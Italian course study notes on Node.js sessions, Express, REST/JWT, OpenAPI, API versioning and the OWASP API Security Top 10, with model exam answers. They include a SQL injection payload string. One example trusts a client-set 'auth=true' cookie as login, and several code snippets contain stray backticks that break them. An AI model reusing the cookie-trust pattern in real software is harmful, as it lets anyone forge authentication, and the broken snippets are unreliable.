          body = Buffer.concat(body).toString();
          resolve(parseRequestBodyString(body));
        });
    });
  }
  ```
  ```js
  function parseRequestBodyString(body) {
    let data = {};
    for (let slice of body.split("&")) {
      let [paramName, paramValue] = slice.split("=");
      paramName = decodeURIComponent(paramName.replace(/\+/g, " "));
      paramValue = decodeURIComponent(paramValue.replace(/\+/g, " "));
      data[paramName] = paramValue;
    }
    return data;
  }
  ```

## Lezione 16 — Sessioni in Node.js

- **HTTP è stateless** → ogni request indipendente; lo stato (login) va portato dal client. Due approcci: cookie vs sessione web.
  - Domanda tipica: "Perché HTTP è stateless e come si gestisce lo stato?" Schema: (1) ogni richiesta è indipendente, il server non ricorda le precedenti; (2) lo stato (es. login) va ri-portato dal client a ogni richiesta; (3) due strategie: cookie (stato nel client, id univoco + Set-Cookie) o sessione web (stato sul server, client tiene solo l'id); (4) motivazione: senza portatore di stato non si distingue un utente dall'altro tra una richiesta e l'altra.
- **Cookie approach** → il server genera un id univoco, lo manda al client con `Set-Cookie: id; Max-Age=...`; il client lo rimanda a ogni richiesta; il server verifica l'id.
  - `Max-Age` = durata; assente/0 → cookie di sessione (muore alla chiusura).
  ```js
  if (isAuthenticated) {
    response.writeHead(302, {
      "Location": "/",
      "Set-Cookie": [
        `auth=true; max-age=${60*60}`,
        `username=${user.username}; max-age=${60*60}`
      ]
    });
    response.end();
  }
  ```
  ```js
  function checkUserAuthentication(request) {
    let cookies = parseCookies(request);
    if (cookies.auth) return [true, cookies.username];
    return [false, undefined];
  }
  ```
- **parseCookies manuale** → split di `Cookie` header su `;` e `=`, build di object.
  ```js
  function parseCookies(request) {
    const list = {};
    const header = request.headers?.cookie;
    header?.split(';').forEach(cookie =>` {
      const [name, ...rest] = cookie.split('=');
      list[name?.trim()] = decodeURIComponent(rest.join('=').trim());
    });
    return list;
  }
  ```
- **Limiti cookie** → ~4096 byte per cookie, ~20–50 cookie per dominio → non ci metti dati grossi, solo un id.
- **Sessione web (RFC 6265)** → stato sul server (in memoria, `Map` keyed da id); il client tiene solo l'id. `Session` class con `get/set/destroy`.
  - Vantaggio vs cookie puro: dati grandi lato server, revoca immediata.
  ```mermaid
  sequenceDiagram
    participant UA as User A
    participant UB as User B
    participant S as Application Server
    UA->>S: POST /login usr=john pwd=pass
    S-->>UA: 200 OK Set-Cookie: SID=ahs37
    UA->>S: GET /todos Cookie: SID=ahs37
    S-->>UA: 200 OK con la lista di todo di john
    UB->>S: GET /todos
    S-->>UB: Redirect alla pagina di login
  ```
  ```js
  class Session {
    constructor() { this.sessionStore = new Map(); }
    createSession() {
      let sessionId = this.generateNewSessionId();
      this.sessionStore.set(sessionId, new Map());
      return sessionId;
    }
    storeSessionData(sessionId, key, value) {
      return this.getSessionById(sessionId)?.set(key, value);
    }
  }
  ```
  ```js
  if (isAuthenticated) {
    let sessionId = session.createSession();
    session.storeSessionData(sessionId, "username", user.username);
    session.storeSessionData(sessionId, "auth", true);
    response.writeHead(302, {
      "Location": "/",
      "Set-Cookie": [`sessionId=${sessionId}; max-age=${60*60}`]
    });
    response.end();
  }
  ```
- **URL rewriting** → id di sessione nell'URL (`/cart?id=...`); utile quando i cookie sono bloccati; svantaggio: leak via share/log.
- **Hidden form fields** → id di sessione in `<input type=hidden>`; solo per POST, si perde col link.
- **JWT** → token firmato (header.payload.signature); la firma garantisce integrità e autenticità, non cifratura.
  - Domanda tipica: "Cosa garantisce la firma di un JWT?" Schema: (1) il JWT = header.payload.signature, firmato con chiave (HMAC o RSA); (2) la firma garantisce integrità (payload non manomesso) e autenticità (emesso da chi possiede la chiave); (3) NON garantisce segretezza: il payload è solo base64url, leggibile da chiunque; (4) motivazione: per dati sensibili serve cifratura (JWE) o payload minimo.
- **CSRF** → un sito malevolo induce il browser a inviare una richiesta con il cookie di sessione già allegato.
  - Difese: token CSRF per-request, SameSite cookie, verificare origin.
  - Domanda tipica: "Cos'è CSRF e come si previene?" Schema: (1) attacco che sfrutta il fatto che il browser allega automaticamente i cookie alla richiesta; (2) l'attaccante fa partire una richiesta verso il sito target mentre l'utente è autenticato; (3) difese: token CSRF unicus per sessione/form, attributo SameSite, controllo Origin/Referer; (4) motivazione: il cookie viaggia da solo, serve un segreto che l'attaccante non conosce.
- **Logout globale** → invalidi l'id di sessione sul server (destroy) per tutte le richieste successive.
  - Domanda tipica: "Come implementi un logout globale?" Schema: (1) il logout è lato server: distruggi la sessione (Map.delete id) e mandi `Set-Cookie` con Max-Age=0 per rimuoverlo; (2) così gli id rubati/scaduti non sono più validi; (3) motivazione: HTTP stateless, l'unica revoca reale è lato server; (4) limite: se usi solo cookie firmati senza stato, la revoca richiede blacklist o short expiry.

## Lezione 17 — Web Frameworks: Express

- **Libreria vs framework** → libreria: tu chammi il codice (controllo tuo); framework: il framework chammi te (inversione).
  - Domanda tipica: "Differenza tra libreria e framework?" Schema: (1) libreria = codice riutilizzabile che TU invochi puntualmente; (2) framework = scheletro che controlla il flusso e invoca il tuo codice (hooks/callback); (3) principio: Inversion of Control / "Hollywood law" (non chiamare gli estranei, chiamano loro te); (4) motivated: il framework dà struttura (routing, middleware) ma limita le scelte.
- **Opinionated vs unopinionated** → opinionated impone convenzioni/struttura ( Rails, Django); unopinionated ti lascia decidere (Express, Node puro).
  - Domanda tipica: "Cos'è un framework opinionated?" Schema: (1) opinionated = imposta struttura, convenzioni e scelte obbligatorie; (2) vantaggio: coerenza, onboarding, meno decisioni; (3) svantaggio: rigidità, devi adattarti a sue regole; (4) contrasto: unopinionated (Express) = solo primitive (routing, middleware), ti fai la struttura da solo.
- **Routing Express** → `app.METHOD(path, handler)`; path letterali, regex, o param `:id`; handler = `(req,res,next)`.
  - `app.route(path).get().post()` = catena più method sullo stesso path.
  - `express.Router()` = router modulare montato con `app.use`.
  - Domanda tipica: "Come definisci rotte con parametri in Express?" Schema: (1) `app.get('/users/:id', handler)` con param in `req.params.id`; (2) supporta anche regex e `app.route` per più verb sullo stesso path; (3) motivazione: routing dichiarativo e modulare via `Router`; (4) limite: l'ordine delle rotte conta, la prima che matcha vince.
  ```js
  import express from "express";
  const app = express(); // crea un'applicazione Express
  app.get('/', (req, res) =>` { res.send('Hello World!'); });
  app.listen(3000);
  ```
  ```js
  app.get("/hello", (req, res) =>` { res.send("Hello"); });
  app.post("/hello", (req, res) =>` { res.send("Hello Post"); });
  ```
  ```js
  app.get("/webtech", (req, res) =>` { res.send("Web Technologies!"); });
  // corrisponde a /webtech, /wirelesstech, /whatever-tech, ...
  app.get(/^\w.*tech$/, (req, res) =>` { res.send("Regex!"); });
  ```
  ```js
  // GET /student/42/exams/TecWeb
  app.get("/student/:student_id/exams/:exam_name",
      (req, res) =>` { res.send(req.params); }
  ); // {"student_id":"42","exam_name":"TecWeb"}
  ```
  ```js
  let f1 = function (req, res, next) { console.log("f1"); next(); };
  app.get("/handlers", [f1, f2, f3], (req, res) =>` {
      res.send("Done with all handlers");
  });
  ```
  ```js
  app.route('/book')
      .get((req, res) =>` { res.send('Get a random book'); })
      .post((req, res) =>` { res.send('Add a book'); })
      .delete((req, res) =>` { res.send('Delete a book'); });
  ```
  ```js
  // router.js
  export const router = express.Router();
  router.get("/echo/:value", (req, res) =>` { res.send(req.params.value); });
  // index.js
  app.use("/custom", echoRouter);
  ```
- **Metodi res.*** → `send`, `json`, `status`, `redirect`, `cookie`, `download`, `type`.
  - `res.redirect(302, url)`, `res.cookie(name,val,{maxAge})`, `res.status(n).json(...)`.
  ```js
  app.set("view engine", "pug");
  app.get("/example", (req, res) =>` {
      res.locals.items = [{name: "Web tech.", grade: "A+"}];
      res.render("example"); // items è disponibile nella vista
  });
  ```
- **Middleware** → funzione `(req,res,next)` registrata con `app.use`; eseguita in ordine; `next()` passeda al successivo, altrimenti la richiesta si ferma.
  - Ordine = ordine di registrazione; un middleware che non chiama `next` blocca la catena.
  - Domanda tipica: "Cos'è un middleware in Express e perché l'ordine conta?" Schema: (1) middleware = funzione (req,res,next) nella catena di elaborazione; (2) si registra con app.use e gira in ordine di registrazione; (3) deve chiamare next() per passare, altrimenti chiude la richiesta; (4) motivazione ordine: es. static/logger/prima delle rotte, error-handler per ultimo; un middleware mal posizionato non vede le richieste giuste.
  ```js
  export function addTimestamp(req, res, next) {
      req.timestamp = new Date();
      next();
  }
  app.use(addTimestamp); // monta il middleware sul path "/"
  app.get('/', (req, res) =>` { res.send(`Ts: ${req.timestamp}`); });
  ```
- **Gestione errori** → sync: thrown auto-catturato; async: devi passare `next(err)`; Express 5 gestisce le promise rejection. Error handler = funzione a **4 parametri** `(err,req,res,next)` registrata in coda.
  - Domanda tipica: "Come si definisce un error middleware in Express?" Schema: (1) è una funzione con 4 parametri (err, req, res, next), a differenza dei middleware a 3; (2) si registra alla FINE della catena con app.use; (3) negli handler async devi propagate con next(err), altrimenti Express non lo vede; (4) motivazione: il numero di parametri è il discriminatore che faRecognize Express come error handler.
  ```js
  app.get('/readfile', (req, res, next) =>` {
      fs.readFile('/file-does-not-exist', (err, data) =>` {
          if (err) next(err); // passa l'errore a Express
          else res.send(data);
      });
  });
  ```
  ```js
  app.get('/user/:id', async (req, res) =>` {
      const user = await getUserById(req.params.id);
      res.send(user);
  });
  ```
  ```js
  app.use((err, req, res, next) =>` {
      console.error(err.stack);
      res.status(500).send('Something broke!');
  });
  ```
- **Middleware built-in** → `express.static(dir)` serve file statici; `express.json()`/`express.urlencoded()` parsano il body; `express.session()`, cookie-parser.
  - Domanda tipica: "A cosa servono express.static e express.json?" Schema: (1) express.static(dir) serve i file della cartella dir come risorse statiche (con Content-Type corretto); (2) express.json() popola req.body parsando il JSON in ingresso; (3) motivazione: evitano il parsing manuale di Lez.15; (4) ordine: si montano prima delle rotte che li usano.
  ```js
  app.use(express.static("public")); // montato nella root "/"
  app.use("/static", express.static("public")); // path virtuale "/static"
  ```
  ```js
  app.use(session({ secret: "s3cr37", resave: false, saveUninitialized: false }));
  app.get("/session-counter", (req, res) =>` {
      if (!req.session.count) { req.session.count = 1; } // dati in req.session
      else { req.session.count = req.session.count + 1; }
  });
  ```
- **Flash messages** → `connect-flash`: messaggi che sopravvivono a un redirect (one-shot), es. dopo login/logout.
  ```js
  app.get("/redirect", (req, res) =>` {
      req.flash("info", "You have been redirected."); // salva
      res.redirect("/showflash");
  });
  app.get("/showflash", (req, res) =>` {
      let infos = req.flash("info"); // consuma i messaggi con chiave "info"
  });
  ```

## Lezione 18 — Web app con Express (ORM, progetto)

- **ORM (Sequelize)** → mappa tabelle/record su oggetti/classi JS; tu scrivi JS, l'ORM genera SQL.
  - Modelli: `define`/`init`; `sync()` crea tabelle, `force:true` ricrea, `alter` adegua.
  - CRUD: `create`, `findAll`, `findByPk`, `update`, `destroy`.
  - Associazioni: `hasOne`, `belongsTo`, `hasMany`, `belongsToMany`; la FK è gestita automaticamente.
  ```js
  import { Sequelize } from "sequelize";
  const database = new Sequelize("sqlite:mydb.sqlite");
  await database.authenticate();
  ```
  ```js
  const User = database.define('User', {
    firstName: { type: DataTypes.STRING, allowNull: false },
    age: { type: DataTypes.INTEGER }, // allowNull default: true
    id: { type: DataTypes.INTEGER, primaryKey: true, autoIncrement: true }
  });
  ```
  ```js
  let riff = await User.create({ name: "Riff Raff", age: 26 });
  ```
  - Domanda tipica: "Cos'è un ORM e quali benefici/difetti ha?" Schema: (1) ORM = ponte object-relational, mappa tabelle↔classi e genera SQL; (2) pro: meno SQL a mano, portabilità, model-centric; (3) contro: overhead, SQL meno ottimizzabile, leaky abstraction per query complesse; (4) motivazione: conviene su CRUD standard, meno su performance-critical.
- **SQL injection** → input non sanito dentro la stringa SQL altera la query; l'ORM con prepared statements la previene.
  - Domanda tipica: "Cos'è la SQL injection e come la si previene?" Schema: (1) attacco che inietta SQL via input utente (es. `' OR '1'='1`); (2) previene con parametri bind/prepared statements (l'ORM li usa) e mai concatenazione; (3) motivazione: i parametri sono dati, non codice; (4) extra: validare input e principio di minimo privilegio sul DB.
- **BOLA (Broken Object Level Authorization)** → accessisci un oggetto senza verificarne la proprietà (es. `/orders/7` di un altro utente).
  - Fix: in ogni handler controlla che l'oggetto appartenga all'utente autenticato.
  - Domanda tipica: "Cos'è BOLA e come lo previeni?" Schema: (1) authorize rotta per oggetto: manca il controllo che la risorsa appartenga al caller; (2) esempio: GET /orders/:id di un altro utente; (3) previeni verificando ownership (id utente della riga == utente di sessione) prima di rispondere; (4) motivazione: l'autenticazione da sola non basta, serve autorizzazione a livello oggetto.
- **Struttura cartelle app** → separazione: models / routes / views / public / config.
- **Config con .env + dotenv** → segreti e porta fuori dal codice, caricati in `process.env`.
- **Ordine middleware to-do app** → static → json/urlencoded → session → auth → rotte → error handler.
  ```js
  app.set("view engine", "pug");
  app.use(morgan('dev'));
  app.use(express.static("public"));
  app.use(express.urlencoded({ extended: false }));
  app.use(session({ secret: 'fu-tzu the great master', resave: false,
    saveUninitialized: false, cookie: { maxAge: 10*60*1000 } }));
  ```
- **enforceAuthentication** → middleware che blocca le rotte protette se manca la sessione (redirect a login).
  ```js
  export function enforceAuthentication(req, res, next) {
    if (!req?.session?.isAuthenticated) {
      req.flash("error", "You must be logged in to access this feature.");
      res.redirect("/auth");
    } else { next(); }
  }
  ```
## Lezione 19 — REST API

### Architettura a due componenti [COPERTURA]
- Server-centric: server = dati (ORM) + business logic (rotte/controller/middleware/sessioni) + presentazione (template); browser riceve HTML dinamico, poi statico.
- Limiti con clienti non-browser: devono **parserare** HTML → trasferimento **inefficiente** (dati superflui) → non **robusto** (modifiche HTML rompono l'estrazione).
- Trend: **Backend** (dati + business logic) e **Frontend** (UI: app nativa o SPA JavaScript), che comunicano via Internet.

### API e REST
- **API** → insieme di modalità con cui i programmi comunicano tra loro. → Alternative (socket TCP/UDP, CORBA, Java RMI, SOAP) poco interoperabili: n API = n protocolli da imparare. → Scelta del corso: usare direttamente i protocolli del web (HTTP).
- **REST** → stile architettonale (non standard, non protocollo): principi per usare gli standard del web nelle API, basato su HTTP e URI. → Interfaccia comune e consistente; stile prevalente per web API.
- Domanda tipica: «Che tipo di protocollo usa REST e perché non un protocollo dedicato?» — REST non è un protocollo ma uno stile architettonale sopra HTTP/HTTPS; un protocollo manuale su TCP/UDP o architetture come CORBA/RMI/SOAP reinventano il web e uccidono l'interoperabilità (ogni API richiederebbe un protocollo nuovo).

### Fondamenti REST
- Ogni risorsa → **URI unica**; risorsa = «qualsiasi cosa abbastanza importante da essere referenziata come cosa a sé», tipicamente (ma non necessariamente) oggetti di dominio persistenti.
- Verbi HTTP per recuperare/manipolare risorse; API **stateless** (niente sessioni lato server → migliora la scalabilità).
- Nome: stato dell'app sul client, stato della risorsa sul server, trasferiti tramite rappresentazioni (JSON, XML).
```json
{ "todos": [
  { "todo": "Learn REST", "done": false },
  { "todo": "Learn JavaScript", "done": true }
] }
```
- Domanda tipica: «REST è stateless: che cosa significa e che vantaggio ha?» — Nessuna sessione lato server: ogni richiesta contiene tutto il contesto; il server non conserva stato tra richieste → scalabilità migliore e caching naturale delle risposte.

### Verbi HTTP su risorse
- `GET /todos` → lista; `GET /todos/<ID>` → singola risorsa; `POST /todos` → crea (dati nel body); `PUT /todos/<ID>` → sostituisce o crea; `DELETE /todos/<ID>` → elimina.
- Domanda tipica: «Come si modellano le operazioni CRUD su una collezione?» — GET legge, POST crea (collettore), PUT sostituisce/crea (item con ID), DELETE elimina (item con ID); il body trasporta la rappresentazione JSON.

### Risorse nidificate
- Gerarchia tra risorse (company → dipartimenti → impiegati) → **nested resources**, es. `GET /sellers/{id}/reviews`. → Regola: ogni risorsa deve avere **una sola URI**.
- Domanda tipica: «Quale richiesta elenca le recensioni del venditore 5?» — `GET /sellers/5/reviews`; la gerarchia si esprime con URI nidificate ma ogni risorsa resta referenziabile con una sola URI.

### Archetipi di risorse [COPERTURA]
- **Document**: concetto singolare, istanza/record (`/leagues/serie-a/teams/napoli`) → nomi singolari.
- **Collection**: directory gestita dal server, il client propone aggiunte ma la risorsa decide (`/leagues`) → nomi plurali.
- **Store**: directory gestita dal client, che crea/legge/aggiorna/cancella (`/users/1234/favourites`) → nomi plurali.
- **Controller**: concetto procedurale, funzione invocabile con parametri (`/alerts/1234/resend`, `/login`) → nomi verbi/frasi verbali.

### Query string: filtering e paginazione [COPERTURA]
- Filtro: `GET /users?role=admin`; parametri strutturati `?age.gt=18&age.lte=40`. → Paginazione: `?size=10&page=2` → risultati dall'11° al 20°.
- Criteri troppo complessi → controller dedicato nella collection/store, es. `POST /users/search` con criteri nel body.

### Implementazione [COPERTURA]
- Come app tradizionali (ascolto richieste HTTP), ma: risposta machine-friendly (JSON) invece di HTML; input in rappresentazione machine-friendly invece di form; niente sessioni → altri schemi di autenticazione.

### Sicurezza: token-based auth
- Autenticazione (utenti legittimi) ≠ autorizzazione (alcuni utenti solo alcune risorse).
- Flusso token-based: 1) client invia username+password → 2) API valida e genera token → 3) token restituito → 4) client lo rimanda nell'header `Authorization` in ogni richiesta autenticata → 5) API lo verifica prima di rispondere.
- Domanda tipica: «Descrivere il flusso di autenticazione token-based.» — Credenziali una sola volta, poi token nell'header `Authorization`; il server verifica il token a ogni richiesta perché è stateless.

### JWT
- **JWT** → standard aperto RFC 7519 per condividere claim in sicurezza; stringa `Header.Payload.Signature` (tre parti separate da `.`).
- Header: tipo token + funzione di hashing (`{"alg":"HS256","typ":"JWT"}`), Base64Url. Payload: claim (personalizzabili; registrato es. `exp` = scadenza), Base64Url. Signature: hash crittografica su header+payload+**secret key** sola del server emittente.
- Warning: Base64Url è **codifica, non cifratura** → contenuto leggibile da chiunque; la sicurezza sta nella firma.
- Domanda tipica: «Che cosa garantisce la firma di un JWT?» — Integrità e autenticità:Chiunque modifichi header/payload senza la secret key invalida la firma; non garantisce segretezza (Base64Url è invertibile).

### Funzioni di hash crittografiche [COPERTURA]
- Mappano input binario arbitrario → digest a dimensione fissa. Proprietà: **praticamente senza collisioni**; facili da calcolare, impossibili da invertire. Firma JWT più complessa di una hash semplice (es. HS256, RS256).

### Express: middleware e auth [COPERTURA]
- Stack tipica: `morgan('dev')` (log), `cors()` (qualsiasi origine), `express.json()` (parsa payload JSON). Error handler: JSON con status/descrizione, `err.status || 500`.
- Token: libreria `jsonwebtoken` — `Jwt.sign({user}, TOKEN_SECRET, {expiresIn})`, `Jwt.verify(token, secret, cb)`.
```js
static issueToken(username) {
  return Jwt.sign({ user: username }, process.env.TOKEN_SECRET,
    { expiresIn: `${24*60*60}s` });
}
static isTokenValid(token, callback) {
  Jwt.verify(token, process.env.TOKEN_SECRET, callback);
}
```
- Middleware auth: legge header `authorization`, estrae token, verifica → assente/non valido `next({status:401})`; valido → `req.username` + `next()`.
- Autorizzazione per risorsa (es. modificare solo i propri to-do): middleware dedicato (`ensureUsersModifyOnlyOwnTodos`) → no permesso = **403 Forbidden**, non 401.

### Regole di design REST [COPERTURA]
- Rilevate da RESTRuler: RC401 (401 per credenziali errate), PluralNoun (collezioni/store plurali), SingularNoun (document singolari), NoTrailingSlash, VerbController, NoCRUDNames, ContentType, DescriptionType, ForwardSlash, NoTunnel (GET/POST non tunnelano altri metodi), GETRetrieve (GET solo per recuperare rappresentazioni), Hyphens, Lowercase, NoUnderscores.

### OpenAPI (antipasto) [COPERTURA]
- Standard formale e aperto per descrivere API HTTP (ex Swagger), descrizioni JSON/YAML; ragioni: standardizzazione, documentazione automatica, code generation, leggibilità umana+machine. Vedi Lezione 20.
```yaml
openapi: 3.1.0
info:
  title: A minimal specification
  version: 0.0.1
paths: {} # No endpoints defined
```

```js
/**
 * @swagger
 * /auth:
 *   post:
 *     description: Authenticate user
 */
authenticationRouter.post("/auth", async (req, res) =>` { /* ... */ });
```

## Lezione 20 — API REST: documentazione, evoluzione e hardening

### OpenAPI
- **OpenAPI** → standard aperto e formale per descrivere API HTTP, ex *Swagger*; standard più adottato industrialmente. Ragioni: standardizzazione, documentazione automatica, code generation (client + stub server), leggibilità umana e machine (discovery).
- Specifica minima (documento JSON/YAML che rappresenta un oggetto JSON): `openapi` (versione della specifica), `info` (metadati: title, version), `paths` (endpoint).
```yaml
openapi: 3.1.0
info:
  title: A minimal specification
  version: 0.0.1
paths: {} # nessun endpoint definito
```
- Domanda tipica: «Quali sono i tre campi alla radice di una specifica OpenAPI?» — `openapi` (versione), `info` (titolo/versione API), `paths` (endpoint con metodi, parametri, request body, risposte). Esempio minimo: `openapi: 3.1.0 / info: {title, version} / paths: {}`.

### Paths
- Ogni endpoint è un **path**: per endpoint i metodi HTTP supportati; per metodo parametri di input (path parameter, header, …), eventuale request body, risposte possibili.
- Es. `/auth` POST: body `{usr, pwd}`, risposte `200` ok / `401` credenziali non valide.
```yaml
/auth:
  post:
    requestBody:
      content:
        application/json:
          schema: { type: object, properties: { usr: {type: string}, pwd: {type: string} } }
    responses:
      "200": { description: User authenticated }
      "401": { description: Invalid credentials }
```
- Domanda tipica: «Che cosa descrive un path nella specifica?» — Metodi supportati, parametri attesi, request body e risposte di un endpoint; è la base per documentazione e code generation.

### Strumenti e code generation [COPERTURA]
- **Swagger Editor** (specifica + anteprima), **Swagger Codegen** (codice dalla specifica), **Swagger UI** (doc interattiva); alternativa gratuita `openapi-generator.tech`.
- Server: solo stub (ASP.NET, Go, Java, JaxRS, Micronaut, Kotlin, Node.js, Flask, Scala, Spring). Client: SDK in C#, Dart, Go, Java, JavaScript, Kotlin, PHP, Python, R, Ruby, Scala, Swift, TypeScript.

### OpenAPI-driven development [COPERTURA]
- Specifica definita **prima** del codice → massima code generation, indipendenza tra team (front-end, back-end, QA), allineamento degli stakeholder.

### Contratto API [COPERTURA]
- **Impegno** verso i clienti all'esposizione di un'API, anche non scritto. Include: percorsi URL e metodi, formato request/response body, status code, requisiti di autenticazione/autorizzazione, formato errori, aspettative di performance.

### Evoluzione: cause [COPERTURA]
- Cambiano regole di business, requisiti frontend, app mobile (nuovi campi), modello dati insufficiente, problemi di performance, requisiti di sicurezza, integrazioni terze parti.

### Cambiamenti sicuri vs breaking
- **Sicuro** = non influisce su clienti esistenti; **breaking** = può far smettere di funzionare i clienti.
- Sicuri: aggiungere endpoint, aggiungere campo opzionale in request/response, aggiungere filtro con default, rifattorizzare interno senza cambiare comportamento.
- Breaking: rinominare/rimuovere campo, cambiare tipo di campo, cambiare status code, cambiare formato errori, cambiare semantica endpoint, cambiare requisiti auth.
- Es. sostituire `completed: boolean` con `status: TODO|IN-PROGRESS|DONE` è breaking; aggiungere campo è sicuro perché i client ignorano campi sconosciuti.
- Domanda tipica: «Quale cambiamento è breaking: aggiungere un campo opzionale o rinominare un campo?» — Rinominare un campo (o cambiarne tipo/status code/semantica) è breaking; aggiungere campo opzionale è sicuro perché i client tolerano campi sconosciuti.

### Versionamento [COPERTURA]
- Quando la retro-compatibilità si rompe: mantenere online entrambe le versioni, client usano versioni diverse.
- **URI versioning** (`/api/v1/tasks`, `/api/v2/tasks`): facile da capire/testare/documentare/instradare, ma duplica controller e router. **Header**: `X-API-Version: 2` o `Accept: application/vnd.academy.tasks.v2+json`.
- Regole: nessuna nuova versione per piccoli cambiamenti (solo breaking); più versioni contemporanee = grosso sforzo; pratica: aggiungere senza versionare, rimuovere/ridefinire con versionamento.

### Deprecation e sunset
- Ciclo di vita: **Active** (raccomandata) → **Deprecated** (funziona, migrare) → **Sunset** (annunciata data rimozione) → **Removed**.
- Non rompere i client in silenzio: preavviso equo + header di avvertimento: `Deprecation: true`, `Sunset: Wed, 31 Dec 2026 23:59:59 GMT`, `Link: `< /docs/migrate-v1-to-v2>`  rel="deprecation"`.
- Spring Boot: header sulla `ResponseEntity`; Django Ninja: assegnati sulla risposta.
```http
HTTP/1.1 200 OK
Deprecation: true
Sunset: Wed, 31 Dec 2026 23:59:59 GMT
Link: `< /docs/migrate-v1-to-v2>`  rel="deprecation"
```
- Domanda tipica: «Quali header comunicano il deprecamento?» — `Deprecation`, `Sunset` (data di rimozione) e `Link` con `rel="deprecation"` verso la doc di migrazione.

### OWASP API Security Top 10 [COPERTURA]
- 1 BOLA, 2 Broken Authentication, 3 Broken Object Property Level Authorization, 4 Unrestricted Resource Consumption, 5 Broken Function Level Authorization, 6 Unrestricted Access to Sensitive Business Flows, 7 SSRF, 8 Security Misconfiguration, 9 Improper Inventory Management, 10 Unsafe Consumption of APIs.

### BOLA
- Client autenticato richiede oggetto che non gli appartiene (es. `GET /api/tasks/42` di altro utente); si confia troppo sulla sola autenticazione.
- Autenticazione dice **chi** è il client, non **che cosa** può fare: ogni accesso a oggetto deve verificare la **proprietà** (es. filtro per `owner` nella query).
- Domanda tipica: «Che cos'è BOLA e come si mitiga?» — Broken Object Level Authorization: accessi a oggetti di altri utenti con sessione valida; mitigazione: controllo di proprietà su ogni oggetto (filtro per proprietario), mai affidarsi solo all'autenticazione.

### Broken Authentication [COPERTURA]
- Impatto: controllo di account altrui. Vulnerabile se: chiave segreta JWT esposta/prevedibile, password deboli, operazioni sensibili senza conferma password, token non validati (es. ignora scadenza), brute force senza lockout.

### Broken Object Property Level Authorization [COPERTURA]
- Accesso non autorizzato a proprietà private/sensibili → divulgazione dati; vulnerabile se espone proprietà sensibili o ne permette modifica/aggiunta/eliminazione; difetto tipico: restituire modelli direttamente senza DTO/schema.

### Unrestricted Resource Consumption [COPERTURA]
- Nessuna limite a interazioni/consumi → DoS o costi. Limiti da impostare: execution timeout, rate limit, memoria massima, numero processi, dimensione file upload, record per pagina, limiti di spesa verso terze parti.

### Rate limiting [COPERTURA]
- **Meccanismo** che limita richieste per utente/funzionalità per unità di tempo. Utile: abusi, brute-force, costi, fair usage, endpoint costosi, sovraccarichi.
- Express: `express-rate-limit` (`windowMs`, `limit`); Django Ninja: throttling globale/router/metodo (`AnonRateThrottle("1/s")`); Spring: Bucket4j. Limite superato → **429 Too Many Requests**.
```js
const limiter = rateLimit({
  windowMs: 60 * 1000,
  limit: 10, // max richieste per finestra temporale
})
app.use(limiter)
```

### Broken Function Level Authorization [COPERTURA]
- Funzionalità non autorizzate accessibili: es. operazione staff `DELETE /api/tags/{id}` con controllo errato o assente.

### Unrestricted Access to Sensitive Business Flows [COPERTURA]
- Flussi sensibili: acquisto (scalping scorte), commenti/post (spam), prenotazione (slot occupati). Mitigazione: identificare flussi + device fingerprinting, human-detection, pattern d'uso non umani, blocco IP.

### SSRF [COPERTURA]
- Endpoint che chiede URI remoti forniti dal client: se non validato, attaccante forza richieste a destinazioni inattese → esposizione di dati sensibili.

### Security Misconfiguration [COPERTURA]
- Configurazioni complesse trascurate: debug/dev in produzione con stack trace, TLS non configurato, patch mancanti.

### Error responses [COPERTURA]
- Gli errori fanno parte del contratto: prevedibili e consistenti, es. `{error: "VALIDATION_ERROR", message, details:{field}}`. Non far trapelare internals (es. `NullPointerException at TaskService.java:47`).
```json
{
  "error": "VALIDATION_ERROR",
  "message": "Title must not be blank",
  "details": { "field": "title" }
}
```

### Improper Inventory Management [COPERTURA]
- Non sapere quali endpoint/versioni/ambienti sono esposti; API vecchie dimenticate raggiungibili → auth debole, authz mancante, vulnerabilità note.

### Unsafe Consumption of APIs [COPERTURA]
- Fidarsi dei dati di terze parti più che dei client: servizi esterni fuori controllo, possono essere compromessi/reindirizzare/inviare payload malevoli (es. SQL injection).

### Osservabilità [COPERTURA]
- Domande: app in esecuzione? DB raggiungibile? richieste fallite? endpoint lenti? 401/403/404/500? rate limit superati? vecchie versioni usate? Senza osservabilità i problemi di produzione sono congetture.
- **Spring Boot Actuator**: `management.endpoints.web.exposure.include=*`; `GET /actuator/health` → `UP`, `DOWN`, `OUT_OF_SERVICE`, `UNKNOWN`; `/actuator/metrics` ed `/actuator/metrics/{name}`.
- **Django Ninja**: health check senza auth con query semplice (`SELECT 1`).
```python
@api.get("/health", auth=None)
def health(request):
    with connection.cursor() as cursor:
        cursor.execute("SELECT 1")
    return {"status": "ok", "database": "ok"}
```
- Logging sì: fallimenti auth/authz, violazioni rate limit, errori server imprevisti, uso API deprecate, azioni amministrative, modifiche ai dati, guasti servizi esterni. Logging no: password, token, header `Authorization` completo, dati personali sensibili, corpi richiesta completi di default. I log possono diventare essi stessi un rischio sicurezza.

## Lezione 21 — CMS (headless) e GraphQL

### Sfide dei contenuti [COPERTURA]
- Contenuti cambiano spesso e crescono esponenzialmente (~7M pagine Wikipedia). Codificare pagine a mano richiede competenze e rallenta; chi cura i contenuti non è sviluppatore; gestire versioni non è banale; imporre un flusso di lavoro strutturato è difficile.

### CMS
- **CMS** → web application per modifica collaborativa, organizzazione e pubblicazione di contenuti **senza scrivere codice**, via UI propria; utenti non tecnici gestiscono i contenuti senza dipendere dagli sviluppatori; usato per blog, news, e-commerce.
- Funzionalità tipiche: web publishing, formattazione con editor WYSIWYG, version control, indicizzazione/ricerca/retrieval, auth con permessi per gruppi, media manager, estensibilità con temi e plugin.
- Domanda tipica: «Che cos'è un CMS e a chi serve?» — Web app per gestire/pubblicare contenuti senza codice tramite UI; serve a utenti non tecnici per aggiornare contenuti senza dipendere dagli sviluppatori.

### Architetture: CMA/CDA e monolite
- CMS tradizionale = **CMA** (Content Management Application: utenti non tecnici gestiscono i contenuti) + **CDA** (Content Delivery Application: rende i contenuti disponibili agli utenti finali).
- Architettura **monolitica**: CMA e CDA strettamente integrate → facile da distribuire/gestire, ma poco flessibile e canali limitati (priorità output web; e se serve una REST API?).
```mermaid
flowchart LR
  e[Editor di contenuti] -->` cma[CMA]
  cma -->` cda[CDA]
  cda -->` u[Utenti finali]
```
- Domanda tipica: «Che cosa sono CMA e CDA?» — CMA gestisce i contenuti lato editor, CDA li delivery agli utenti finali; nei CMS tradizionali sono integrate in un monolite.

### Headless CMS
